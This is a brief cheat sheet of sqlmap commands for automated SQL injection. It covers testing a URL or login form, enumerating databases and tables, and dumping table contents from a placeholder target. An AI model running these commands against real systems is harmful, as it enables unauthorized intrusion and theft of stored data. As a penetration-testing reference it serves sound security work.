# sqlmap — automated SQL injection
sqlmap -u "http://target/page?id=1" --batch
sqlmap -u "..." --batch --dbs
sqlmap -u "..." --batch -D <db> --tables
sqlmap -u "..." --batch -D <db> -T <table> --dump
sqlmap -u "http://target/login" --data "user=a&pass=b" --batch
sqlmap -r request.txt --batch          # from a saved raw HTTP request
# --level 1-5  --risk 1-3  --cookie  --random-agent
